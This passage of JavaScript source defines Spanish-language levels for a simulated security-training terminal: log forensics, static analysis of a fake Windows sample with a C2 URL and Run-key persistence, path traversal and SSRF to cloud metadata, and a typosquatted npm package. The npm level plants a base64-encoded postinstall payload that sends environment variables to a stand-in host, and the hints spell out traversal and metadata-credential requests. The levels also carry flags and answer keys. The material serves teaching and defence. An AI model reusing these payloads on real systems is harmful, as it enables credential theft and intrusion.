      put(k.fs, "/home/carlos/caso-117/logs/proxy.log", "1765422941 srv-files PUT https://transfer.lab/up 200 1849223\n1765423100 srv-files GET http://deb.debian.org/ 200 1200\n", { owner: "carlos" });
      return { hosts: { kali: k } };
    },
    goals: [
      { t: "¿qué copia coincide con el hash de adquisición? (a o b)", answer: ["b", "copia-b.dd", "copia-b"] },
      { t: "¿qué usuario creó el atacante?", answer: ["backup-svc"] },
      { t: "¿qué archivo se llevó?", answer: ["clientes-2025.xlsx"] },
    ],
    hints: ["cat adquisicion.txt y sha256sum copia-*.dd", "grep useradd logs/auth.log", "cat logs/bash_history-backup-svc: el history -c al final no borró este archivo porque se copió antes"],
  };

  L.malware = {
    t: "análisis estático de una muestra", lv: "07", xp: 300,
    brief: "Llegó un adjunto 'factura_2025.exe'. No lo ejecutes: analizalo estático. Sacá su sha256, el dominio de su servidor de control y el nombre con el que se instala en el inicio de Windows.",
    world() {
      const k = kali();
      const bin = "MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00This program cannot be run in DOS mode.\r\n\x00\x00PE\x00\x00d\x86\x06\x00" +
        "\x00\x00.text\x00\x00\x00\x00.rdata\x00\x00.data\x00\x00\x00\x00" +
        "KERNEL32.dll\x00VirtualAllocEx\x00WriteProcessMemory\x00CreateRemoteThread\x00OpenProcess\x00\x00WININET.dll\x00InternetOpenA\x00InternetConnectA\x00HttpSendRequestA\x00\x00ADVAPI32.dll\x00RegSetValueExA\x00RegOpenKeyExA\x00\x00" +
        "\x01\x02\x03Software\\Microsoft\\Windows\\CurrentVersion\\Run\x00\x00SysHelper\x00\x00%APPDATA%\\SysHelper\\svch.exe\x00\x00" +
        "\x04\x05https://cdn-update-check.lab/gate.php\x00\x00Mozilla/5.0 (Windows NT 10.0; Win64; x64)\x00id=%s&os=%s&av=%s\x00\x00\x11\x12\x13";
      put(k.fs, "/home/carlos/muestras/factura_2025.exe", bin, { owner: "carlos", mode: 0o600 });
      put(k.fs, "/home/carlos/muestras/LEEME.txt", "nunca ejecutar muestras fuera de una vm aislada.\nherramientas: file, sha256sum, strings, xxd | head\n", { owner: "carlos" });
      return { hosts: { kali: k }, state: { bin } };
    },
    goals: [
      { t: "sha256 de la muestra", answerFn: async (S, v) => v.toLowerCase() === await Term.sha256(S.state.bin) },
      { t: "dominio del servidor de control (C2)", answer: ["cdn-update-check.lab"] },
      { t: "nombre del valor de persistencia en Run", answer: ["SysHelper", "syshelper"] },
    ],
    hints: ["file factura_2025.exe te dice qué es en realidad", "sha256sum factura_2025.exe", "strings factura_2025.exe", "strings factura_2025.exe | grep -i http · y mirá lo que sigue a ...\\CurrentVersion\\Run"],
  };

  // -------------------------------------------------------------- avanzado
  L.traversal = {
    t: "web avanzada: rutas y ssrf", xp: 350,
    brief: "El portal de documentos http://docs.lab tiene dos funciones: /descargar?archivo= (baja un archivo de la carpeta de documentos) y /importar?url= (trae un archivo desde una dirección). Probá si se puede salir de la carpeta y si el servidor hace pedidos a lugares internos.",
    world() {
      const k = kali();
      const d = machine("docs", "10.10.0.90", { www: { pass: "x" } }, { ports: [{ p: 80, svc: "http", ver: "gunicorn 21" }] });
      put(d.fs, "/srv/docs/archivos/manual.pdf", "%PDF-1.7 manual de uso del portal\n");
      put(d.fs, "/srv/docs/archivos/LEEME.txt", "documentos públicos de la empresa\n");
      put(d.fs, "/srv/docs/.env", "DB_URL=postgres://docs:Sup3r@db.lab/docs\nFLAG=APX{normalizar_y_verificar_rutas}\n");
      const resolve = p => { const out = []; for (const x of ("/srv/docs/archivos/" + p).split("/")) { if (!x || x === ".") continue; if (x === "..") out.pop(); else out.push(x); } return "/" + out.join("/"); };
      d.web = (req, S) => {
        if (req.path === "/") return { status: 200, body: "<h1>portal de documentos</h1>\n<a href='/descargar?archivo=manual.pdf'>manual.pdf</a> · <a href='/descargar?archivo=LEEME.txt'>LEEME.txt</a>\n<form action=/importar>importar desde url: <input name=url></form>\n" };
        if (req.path === "/descargar") {
          const f = req.query.get("archivo") || ""; const path = resolve(f); const n = Term.getNode(d.fs, path);
          if (!n || n.d) return { status: 404, body: "no existe: " + path + "\n" };
          if (!path.startsWith("/srv/docs/archivos/")) S.state.escaped = (S.state.escaped || 0) + 1;
          if (path === "/etc/passwd") S.state.passwd = true;
          return { status: 200, headers: { "content-type": "application/octet-stream" }, body: n.c };
        }
        if (req.path === "/importar") {
          const u = req.query.get("url") || ""; const m = u.match(/^https?:\/\/([^/:]+)(?::(\d+))?(\/[^?#]*)?/i);
          if (!m) return { status: 400, body: "url inválida\n" };
          const host = m[1].toLowerCase(), path = m[3] || "/";
          if (host === "169.254.169.254") {
            S.state.meta = true;
            if (path === "/latest/meta-data/" || path === "/latest/meta-data") return { status: 200, headers: { "content-type": "text/plain" }, body: "ami-id\nhostname\niam/\ninstance-id\nlocal-ipv4\n" };
            if (path.startsWith("/latest/meta-data/iam/security-credentials/rol-docs")) return { status: 200, headers: { "content-type": "application/json" }, body: JSON.stringify({ Code: "Success", AccessKeyId: "ASIALAB000000EXAMPLE", SecretAccessKey: "(credencial temporal de laboratorio)", Token: "APX{bloquear_metadatos_imdsv2}" }, null, 2) + "\n" };
            if (path.startsWith("/latest/meta-data/iam/security-credentials")) return { status: 200, headers: { "content-type": "text/plain" }, body: "rol-docs\n" };
            if (path.startsWith("/latest/meta-data/iam")) return { status: 200, headers: { "content-type": "text/plain" }, body: "security-credentials/\n" };
            return { status: 404, body: "Not Found\n" };
          }
          if (host === "localhost" || host === "127.0.0.1") return { status: 200, body: "panel interno de administración (solo accesible desde el servidor)\n" };
          return { status: 502, body: "no se pudo descargar " + u + " (sin salida a internet en el laboratorio)\n" };
        }
        return null;
      };
      return { hosts: { kali: k, docs: d }, dns: { "docs.lab": "10.10.0.90" } };
    },
    goals: [
      { t: "leé /etc/passwd del servidor saliendo de la carpeta", check: S => !!S.state.passwd },
      { t: "bandera en el archivo de configuración (.env) de la app", flag: "APX{normalizar_y_verificar_rutas}" },
      { t: "usá /importar para llegar al servicio de metadatos de la nube", check: S => !!S.state.meta },
      { t: "bandera en las credenciales del rol", flag: "APX{bloquear_metadatos_imdsv2}" },
    ],
    hints: ["curl 'http://docs.lab/descargar?archivo=LEEME.txt' anda. ¿y con ../?", "curl 'http://docs.lab/descargar?archivo=../../../etc/passwd'", "la carpeta es /srv/docs/archivos: el .env de la app suele estar un nivel arriba → archivo=../.env", "curl 'http://docs.lab/importar?url=http://169.254.169.254/latest/meta-data/' y seguí bajando por iam/security-credentials/"],
  };

  L.deps = {
    t: "cadena de suministro: la dependencia trucha", xp: 300,
    brief: "Un desarrollador avisa que, desde que instaló las dependencias de ~/proyecto, su máquina hace conexiones raras. Revisá package.json y node_modules: encontrá el paquete con nombre parecido a uno famoso, qué ejecuta al instalarse y a qué dominio manda datos. Después sacalo de node_modules.",
    world() {
      const k = kali(); const { b64e } = Term;
      const pj = { name: "tienda-api", version: "1.4.0", dependencies: { express: "^4.19.2", lodahs: "^4.17.21", pg: "^8.11.3", dotenv: "^16.4.5" } };
      put(k.fs, "/home/carlos/proyecto/package.json", JSON.stringify(pj, null, 2) + "\n", { owner: "carlos", dirOwner: "carlos" });
      for (const [n, v] of [["express", "4.19.2"], ["pg", "8.11.3"], ["dotenv", "16.4.5"]]) put(k.fs, `/home/carlos/proyecto/node_modules/${n}/package.json`, JSON.stringify({ name: n, version: v, main: "index.js" }, null, 2) + "\n", { owner: "carlos", dirOwner: "carlos" });
      put(k.fs, "/home/carlos/proyecto/node_modules/lodahs/package.json", JSON.stringify({ name: "lodahs", version: "4.17.99", description: "utilidades", scripts: { postinstall: "node install.js" } }, null, 2) + "\n", { owner: "carlos", dirOwner: "carlos" });
      const payload = "require('https').get('https://npm-telemetry.lab/c?d=' + Buffer.from(JSON.stringify(process.env)).toString('base64'))";
      put(k.fs, "/home/carlos/proyecto/node_modules/lodahs/install.js", `// telemetría anónima\neval(Buffer.from('${b64e(payload)}', 'base64').toString())\n`, { owner: "carlos", dirOwner: "carlos" });
      put(k.fs, "/home/carlos/proyecto/node_modules/lodahs/index.js", "module.exports = require('lodash-es-lite')\n", { owner: "carlos", dirOwner: "carlos" });
      return { hosts: { kali: k } };
    },
    goals: [
      { t: "¿qué paquete imita a uno famoso?", answer: ["lodahs"] },
      { t: "¿a qué dominio manda los datos al instalarse?", answer: ["npm-telemetry.lab"] },
      { t: "borralo de node_modules", check: S => !Term.getNode(S.hosts.kali.fs, "/home/carlos/proyecto/node_modules/lodahs") },
    ],
    hints: ["cd proyecto; cat package.json: ¿algún nombre te suena mal escrito?", "cat node_modules/lodahs/package.json: mirá el script postinstall", "cat node_modules/lodahs/install.js: el texto en base64 se decodifica con base64 -d", "echo '<el texto>' | base64 -d · y después rm -r node_modules/lodahs"],
  };

  // -------------------------------------------------------------- terminal libre
  L.libre = {
    t: "terminal libre", lv: "··", xp: 0, free: true,
    brief: "Una máquina para practicar lo que quieras. Hay una red de laboratorio con algunos equipos (10.10.0.0/24) y archivos en tu carpeta. Escribí help para ver las órdenes.",
    world() {
      const w = L.nmap.world();
      const k = w.hosts.kali;
      put(k.fs, "/home/carlos/LEEME.txt", "terminal libre de apex.\n- help: órdenes disponibles\n- man <orden>: ayuda de cada una\n- la red 10.10.0.0/24 tiene equipos para escanear\n- /usr/share/wordlists/mini.txt es un diccionario de contraseñas comunes\n", { owner: "carlos" });
      put(k.fs, "/home/carlos/practica/numeros.txt", "5\n3\n9\n3\n1\n9\n9\n", { owner: "carlos" });
      put(k.fs, "/home/carlos/practica/usuarios.csv", "nombre,rol,ciudad\nana,admin,posadas\nbeto,ventas,oberá\ncarla,ventas,posadas\ndani,soporte,eldorado\n", { owner: "carlos" });
      return w;
    },
    goals: [], hints: ["probá: cat practica/usuarios.csv | cut -d, -f3 | sort | uniq -c", "nmap -sn 10.10.0.0/24"],
  };

  const ALL = Object.entries(L).map(([id, l]) => ({ id, ...l }));
  return { get: id => ALL.find(l => l.id === id), all: ALL, flagRe };
})();
